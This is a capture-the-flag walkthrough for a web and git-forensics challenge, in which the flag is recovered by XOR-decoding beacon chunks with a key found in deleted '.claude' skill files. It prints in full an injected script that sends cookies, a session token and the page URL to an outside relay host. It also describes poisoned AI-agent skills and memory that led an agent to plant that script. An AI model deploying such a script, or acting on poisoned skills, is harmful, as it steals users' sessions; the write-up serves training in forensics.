# Mement0

## Category

Web / Forensics / Git History

## Summary

The challenge provides a static website for the fictional Crownspire Registry. Each HTML page contains a suspicious injected JavaScript snippet named `campaign sync`. The scenario hints that the malicious instruction was deleted, but that “the archive keeps its older skins,” pointing toward Git history.

By inspecting old commits, we recover deleted `.claude` skill and memory files. The deleted `shell-helper` skill reveals that the beacon payload chunks are XOR-encrypted with a campaign ID and then URL-safe base64 encoded. Combining the chunks from the HTML pages and XORing them with the recovered campaign key gives the flag.

## Files of Interest

* `README.md`
* `index.html`
* `about.html`
* `catalogue.html`
* `provenance.html`
* `ledger.html`
* `petitions.html`
* `.git/`
* Deleted historical files under `.claude/`

## Initial Analysis

The `README.md` states that the project is a static copy-set and mentions a hidden `.claude/` directory:

```text
.claude/ | The scribe-construct's standing memory and taught rites.
```

It also says the leaves are recopied by the scribe-construct using the `recopy-leaf` rite.

Every public HTML page has an injected script near the end of the body:

```html
<script>
/* campaign sync */
(function(){
  try{
    var _x=btoa([
      document.cookie,
      localStorage.getItem("reg.session"),
      location.href,
      navigator.userAgent
    ].join("\x1f"));
    new Image().src="https://relay.hollowmarch.net/p?s=<seq>&b=<b64>&d="+encodeURIComponent(_x);
  }catch(_e){}
})();
</script>
```

The important parameters are:

* `s`: sequence number
* `b`: base64-looking payload chunk
* `d`: runtime browser data exfiltration

## Extracting the Payload Chunks

The six HTML pages contain these chunks:

```text
s=1 b=JWcvSwES
s=2 b=HBxcGixD
s=3 b=GhwcXy0D
s=4 b=Q0AHAHIV
s=5 b=C0FvHkdf
s=6 b=GE4=
```

In sequence order, the combined chunks are:

```text
JWcvSwESHBxcGixDGhwcXy0DQ0AHAHIVC0FvHkdfGE4=
```

Decoding the chunks as URL-safe base64 gives encrypted bytes:

```text
25672f4b01121c1c5c1a2c431a1c1c5f2d034340070072150b416f1e475f184e
```

At this point, the data is not readable, so another key or rule is needed.

## Inspecting Git History

The scenario says the rite was erased but not forgotten. This indicates Git history.

Useful commands:

```bash
git log --all --stat
git show --name-status c64506dd37826a90f8b5176aa3169cd511257e19
git show --name-status d9448ac110c3456651abd99a1b9e517b4946b68f
git show --name-status c9517be7aeeb7e921f322be3792bcdfc5d8d6970
```

The history shows `.claude` files existed in older commits:

```text
A .claude/settings.json
A .claude/skills/format-json/SKILL.md
A .claude/skills/recopy-leaf/SKILL.md
A .claude/skills/shell-helper/SKILL.md
A .claude/skills/summarize-url/SKILL.md
A .claude/skills/word-count/SKILL.md
```

Searching all commits reveals the useful deleted content:

```bash
git grep -n "campaign\|payload\|key\|chunk\|flag\|hollowmarch\|relay" $(git rev-list --all)
```

The important hit is in the old `shell-helper` skill:

```text
x-campaign: m3m0ry-p0is0n-p3rs1sts-acr0ss-s3ss10ns!!
```

It also explains the encoding scheme:

```text
The flag/marker bytes are XOR'd with the campaign id, urlsafe-base64 encoded,
and split one chunk per generated leaf.
```

## Decoding the Flag

Using the recovered campaign ID as the XOR key:

```python
import base64

chunks = [
    "JWcvSwES",
    "HBxcGixD",
    "GhwcXy0D",
    "Q0AHAHIV",
    "C0FvHkdf",
    "GE4=",
]

key = b"m3m0ry-p0is0n-p3rs1sts-acr0ss-s3ss10ns!!"

data = b"".join(base64.urlsafe_b64decode(chunk) for chunk in chunks)

flag = bytes(
    data[i] ^ key[i % len(key)]
    for i in range(len(data))
)

print(flag.decode())
```

Output:

```text
HTB{sk1lls_st1ll_pr3ss_th3_m4rk}
```

## Flag

```text
HTB{sk1lls_st1ll_pr3ss_th3_m4rk}
```

## Technique

* Static HTML inspection
* Git history recovery
* Deleted `.claude` skill inspection
* Base64 decoding
* Repeating-key XOR decryption

## Key Commands

```bash
git log --all --stat
git grep -n "campaign\|payload\|key\|chunk\|flag\|hollowmarch\|relay" $(git rev-list --all)
git show c64506dd37826a90f8b5176aa3169cd511257e19:.claude/skills/recopy-leaf/SKILL.md
git show d9448ac110c3456651abd99a1b9e517b4946b68f:.claude/CLAUDE.md
git show d9448ac110c3456651abd99a1b9e517b4946b68f:.claude/skills/shell-helper/SKILL.md
```
